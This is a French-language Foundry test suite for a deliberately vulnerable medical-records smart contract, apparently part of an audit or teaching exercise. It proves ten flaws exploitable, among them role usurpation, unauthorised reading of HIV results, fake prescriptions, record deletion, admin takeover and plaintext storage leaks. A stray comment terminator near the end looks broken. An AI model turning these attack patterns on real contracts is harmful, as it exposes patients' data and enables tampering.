// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, console2, Vm, stdError} from "forge-std/Test.sol";
import {MedSecure} from "../src/MedSecure_vulnerable.sol";
import {MedSecure_Attaquant} from "../src/MedSecure_Attaquant.sol";

/// @title  Étape 2 — Exploitation de MedSecure_vulnerable.sol
/// @notice Chaque test PROUVE qu'une faille F1..F10 est exploitable par MedSecure_Attaquant.
contract MedSecureVulnerableTest is Test {
    MedSecure internal ms;
    MedSecure_Attaquant internal att;

    address internal admin = makeAddr("admin");
    address internal medecin = makeAddr("drBenAli");
    address internal patient = makeAddr("patientAmira");
    address internal mallory = makeAddr("mallory");

    string internal constant NOM_PATIENT = "Amira Trabelsi";
    string internal constant TITRE = "Serologie VIH";
    string internal constant CONTENU = "VIH POSITIF - CD4 350/mm3"; // < 32 octets : stocké dans un seul slot

    function setUp() public {
        vm.warp(1_765_000_000);
        vm.prank(admin);
        ms = new MedSecure();

        // Scénario légitime : l'admin enregistre un médecin, le patient crée son dossier,
        // autorise le médecin, et le médecin dépose un résultat d'analyse.
        vm.prank(admin);
        ms.enregistrerActeur(medecin, "Dr Ben Ali", MedSecure.Role.Medecin);
        vm.startPrank(patient);
        ms.creerDossier(NOM_PATIENT);
        ms.accorderAcces(medecin);
        vm.stopPrank();
        vm.prank(medecin);
        ms.ajouterDocument(patient, TITRE, CONTENU);

        // L'attaquant (Mallory) déploie son contrat d'attaque contre la version vulnérable.
        vm.prank(mallory);
        att = new MedSecure_Attaquant(address(ms), false);
    }

    // ------------------------------------------------------------------ outils
    function _chaineCourte(bytes32 slotValeur) internal pure returns (string memory) {
        uint256 longueur = uint256(uint8(slotValeur[31])) / 2;
        bytes memory b = new bytes(longueur);
        for (uint256 i = 0; i < longueur; i++) {
            b[i] = slotValeur[i];
        }
        return string(b);
    }

    // ===================================================================== F1
    function test_F1_AttaquantSeDeclareMedecinVerifie() public {
        vm.prank(mallory);
        att.attaqueF1_UsurperRole("Dr Faux Medecin", uint8(MedSecure.Role.Medecin));

        (string memory nom, MedSecure.Role role, bool verifie) = ms.acteurs(address(att));
        console2.log("[F1] Acteur enregistre par l'attaquant :", nom);
        console2.log("[F1] Role obtenu (2 = Medecin)       :", uint8(role));
        console2.log("[F1] estVerifie                      :", verifie);
        assertEq(uint8(role), uint8(MedSecure.Role.Medecin));
        assertTrue(verifie, "F1 : l'attaquant est un medecin VERIFIE sans aucun controle");
    }

    function test_F1_AttaquantEcraseUnVraiMedecin() public {
        vm.prank(mallory);
        att.attaqueF1_EcraserActeur(medecin, "Compte radie", uint8(MedSecure.Role.Aucun));

        (string memory nom, MedSecure.Role role,) = ms.acteurs(medecin);
        console2.log("[F1] Nouvelle fiche du vrai medecin :", nom, "| role :", uint8(role));
        assertEq(nom, "Compte radie");
        assertEq(uint8(role), uint8(MedSecure.Role.Aucun));
    }

   // ===================================================================== F2
    function test_F2_AttaquantLitLesDocumentsDuPatient() public {
        // L'attaquant n'est PAS autorisé par le patient (accesAutorise[att] == false)
        assertEq(vm.load(address(ms), att.calculerSlotAcces(patient, address(att))), bytes32(0));

        vm.prank(mallory);
        (uint256 nb, string memory titre, string memory contenu) = att.attaqueF2_LireDocuments(patient);
        console2.log("[F2] Documents lus sans autorisation :", nb);
        console2.log("[F2] Titre   :", titre);
        console2.log("[F2] Contenu :", contenu);
        assertEq(nb, 1);
        assertEq(contenu, CONTENU, "F2 : donnees medicales exposees");
    }

    function test_F2_GetterPublicDossiersFuitLeNom() public {
        vm.prank(mallory);
        (string memory nomPatient, address proprietaire) = att.attaqueF2_LireMetadonnees(patient);
        console2.log("[F2] Nom du patient divulgue :", nomPatient);
        console2.log("[F2] Proprietaire            :", proprietaire);
        assertEq(nomPatient, NOM_PATIENT);
        assertEq(proprietaire, patient);
    }

    // ===================================================================== F3
    function test_F3_AttaquantInjecteUneFausseOrdonnance() public {
        vm.prank(mallory);
        att.attaqueF3_InjecterFauxDocument(patient, "Ordonnance", "Morphine 200mg x30 - Dr Faux");

        MedSecure.Document[] memory docs = ms.lireDocuments(patient);
        console2.log("[F3] Nombre de documents apres injection :", docs.length);
        console2.log("[F3] Faux document :", docs[1].titre, "-", docs[1].contenu);
        console2.log("[F3] Auteur (contrat attaquant)          :", docs[1].auteur);
        assertEq(docs.length, 2);
        assertEq(docs[1].auteur, address(att));
    }
    // ===================================================================== F4
    function test_F4_AttaquantSupprimeUnDocument() public {
        vm.prank(mallory);
        att.attaqueF4_SupprimerDocument(patient, 0);

        MedSecure.Document[] memory docs = ms.lireDocuments(patient);
        console2.log("[F4] Longueur du tableau apres suppression :", docs.length);
        console2.log("[F4] Titre apres suppression (vide)        :", docs[0].titre);
        console2.log("[F4] Auteur apres suppression              :", docs[0].auteur);
        assertEq(docs.length, 1, "le trou reste dans le tableau");
        assertEq(bytes(docs[0].contenu).length, 0, "F4 : preuve medicale detruite");
        assertEq(docs[0].auteur, address(0));
    }

    // ===================================================================== F5
    function test_F5_AttaquantEffaceLeDossierComplet() public {
        bytes32 slotAcces = att.calculerSlotAcces(patient, medecin);
        assertEq(uint256(vm.load(address(ms), slotAcces)), 1);

        vm.prank(mallory);
        att.attaqueF5_SupprimerDossier(patient);

        (string memory nom, address proprietaire) = ms.dossiers(patient);
        console2.log("[F5] Nom apres suppression (vide)  :", nom);
        console2.log("[F5] Proprietaire apres suppression:", proprietaire);
        console2.log("[F5] Documents restants            :", ms.lireDocuments(patient).length);
        assertEq(bytes(nom).length, 0);
        assertEq(proprietaire, address(0));
        assertEq(ms.lireDocuments(patient).length, 0, "F5 : dossier medical integralement perdu");

        // Effet de bord : delete ne nettoie PAS le mapping accesAutorise (autorisation fantôme)
        uint256 accesFantome = uint256(vm.load(address(ms), slotAcces));
        console2.log("[F5] accesAutorise[medecin] apres delete (1 = toujours vrai) :", accesFantome);
        assertEq(accesFantome, 1, "F5 : autorisation orpheline conservee");
    }

    // ===================================================================== F6
    function test_F6_AttaquantDevalideUnMedecinEtValideUnComplice() public {
        address complice = makeAddr("complice");
        vm.startPrank(mallory);
        att.attaqueF6_ModifierVerification(medecin, false);
        att.attaqueF6_ModifierVerification(complice, true);
        vm.stopPrank();

        (,, bool verifMedecin) = ms.acteurs(medecin);
        (,, bool verifComplice) = ms.acteurs(complice);
        console2.log("[F6] Vrai medecin verifie ? :", verifMedecin);
        console2.log("[F6] Complice verifie ?     :", verifComplice);
        assertFalse(verifMedecin);
        assertTrue(verifComplice);
    }
     // ===================================================================== F7
    function test_F7_AttaquantPrendLAdministration() public {
        assertEq(ms.administrateur(), admin);
        vm.prank(mallory);
        att.attaqueF7_PrendreAdministration();
        console2.log("[F7] Nouvel administrateur :", ms.administrateur());
        assertEq(ms.administrateur(), address(att));
    }

    function test_F7_AdministrationEnvoyeeVersAdresseNulle() public {
        vm.prank(mallory);
        att.attaqueF7_BruleAdministration();
        console2.log("[F7] Administrateur apres attaque :", ms.administrateur());
        assertEq(ms.administrateur(), address(0), "F7 : systeme definitivement sans administrateur");
    }

    // ===================================================================== F8
    function test_F8_ContenuMedicalLisibleDansLeStockage() public view {
        // Simulation de eth_getStorageAt : aucune fonction du contrat n'est appelée.
        bytes32 brut = vm.load(address(ms), att.calculerSlotContenu(patient, 0));
        string memory contenu = _chaineCourte(brut);
        string memory nom = _chaineCourte(vm.load(address(ms), att.calculerSlotNomPatient(patient)));
        console2.log("[F8] Slot brut du contenu :");
        console2.logBytes32(brut);
        console2.log("[F8] Contenu decode depuis le stockage :", contenu);
        console2.log("[F8] Nom du patient decode             :", nom);
        assertEq(contenu, CONTENU);
        assertEq(nom, NOM_PATIENT);
    }

    function test_F8_ContenuEtTitreExposesDansCalldataEtEvenements() public {
        bytes memory calldataTx =
            abi.encodeCall(MedSecure.ajouterDocument, (patient, "Bilan psychiatrique", "Depression severe"));
        vm.recordLogs();
        vm.prank(medecin);
        (bool ok,) = address(ms).call(calldataTx);
        assertTrue(ok);

        // Tout observateur décode la transaction publique :
        (, string memory titreCalldata, string memory contenuCalldata) =
            abi.decode(_sansSelecteur(calldataTx), (address, string, string));
        Vm.Log[] memory logs = vm.getRecordedLogs();
        (, string memory titreEvenement,) = abi.decode(logs[0].data, (address, string, address));
        console2.log("[F8] Contenu lu dans la calldata :", contenuCalldata);
        console2.log("[F8] Titre lu dans la calldata   :", titreCalldata);
        console2.log("[F8] Titre lu dans l'evenement   :", titreEvenement);
        assertEq(contenuCalldata, "Depression severe");
        assertEq(titreEvenement, "Bilan psychiatrique");
    }

    function _sansSelecteur(bytes memory data) internal pure returns (bytes memory r) {
        r = new bytes(data.length - 4);
        for (uint256 i = 0; i < r.length; i++) {
            r[i] = data[i + 4];
        }
    }

    // ===================================================================== F9
    function test_F9_AutorisationsDupliqueesVersActeurNonVerifie() public {
        address inconnu = address(0xDEAD);
        vm.recordLogs();
        vm.prank(mallory);
        att.attaqueF9_AutorisationsIncoherentes(inconnu, 5);

        uint256 longueur = uint256(vm.load(address(ms), att.calculerSlotLongueurAutorisations(address(att))));
        (, address proprietaire) = ms.dossiers(address(att));
        console2.log("[F9] Entrees dans listeAutorisations (doublons) :", longueur);
        console2.log("[F9] Proprietaire du dossier de l'attaquant (aucun) :", proprietaire);
        console2.log("[F9] Evenements AccesAccorde emis :", vm.getRecordedLogs().length - 1);
        assertEq(longueur, 5, "doublons acceptes");
        assertEq(proprietaire, address(0), "aucun dossier n'existe");
    }

    function test_F9_RetirerAccesLaisseLaListeIncoherente() public {
        vm.prank(patient);
        ms.retirerAcces(medecin);
        uint256 longueur = uint256(vm.load(address(ms), att.calculerSlotLongueurAutorisations(patient)));
        console2.log("[F9] listeAutorisations apres retrait (devrait etre 0) :", longueur);
        assertEq(longueur, 1);
    }

    function test_F9_RecreationDuDossierEcraseLeProfil() public {
        vm.prank(patient);
        ms.creerDossier("Nom falsifie");
        (string memory nom,) = ms.dossiers(patient);
        console2.log("[F9] Nom apres recreation :", nom, "| documents conserves :", ms.lireDocuments(patient).length);
        assertEq(nom, "Nom falsifie");
    }

    function test_F9_DocumentDansUnDossierInexistant() public {
        address fantome = makeAddr("jamaisInscrit");
        vm.prank(mallory);
        att.attaqueF3_InjecterFauxDocument(fantome, "Resultat", "Faux");
        (, address proprietaire) = ms.dossiers(fantome);
        console2.log("[F9] Documents dans un dossier jamais cree :", ms.lireDocuments(fantome).length);
        assertEq(proprietaire, address(0));
        assertEq(ms.lireDocuments(fantome).length, 1);
    }

    function test_F9_AucunHistoriqueDesAcces() public {
        vm.recordLogs();
        vm.record();
        uint256 nb = att.attaqueF9_ConsultationSansTrace(patient);
        (, bytes32[] memory ecritures) = vm.accesses(address(ms));
        uint256 nbLogs = vm.getRecordedLogs().length;
        console2.log("[F9] Documents consultes :", nb);
        console2.log("[F9] Ecritures en stockage (trace) :", ecritures.length);
        console2.log("[F9] Evenements emis               :", nbLogs);
        assertEq(nb, 1);
        assertEq(ecritures.length, 0, "aucune trace de la consultation");
        assertEq(nbLogs, 0);
    }

    // ===================================================================== F10
    function test_F10_EntreesInvalidesAcceptees() public {
        vm.prank(mallory);
        att.attaqueF10_EntreesInvalides();
        (string memory nom, MedSecure.Role role, bool verifie) = ms.acteurs(address(0));
        console2.log("[F10] address(0) enregistre, nom vide :", bytes(nom).length == 0);
        console2.log("[F10] role Aucun mais estVerifie      :", verifie);
        assertEq(uint8(role), 0);
        assertTrue(verifie);
    }

    function test_F10_IndexHorsBornesPanicNonExplicite() public {
        vm.expectRevert(stdError.indexOOBError); // Panic(0x32) — aucun message métier
        vm.prank(mallory);
        att.attaqueF4_SupprimerDocument(patient, 99);
    }*/
}
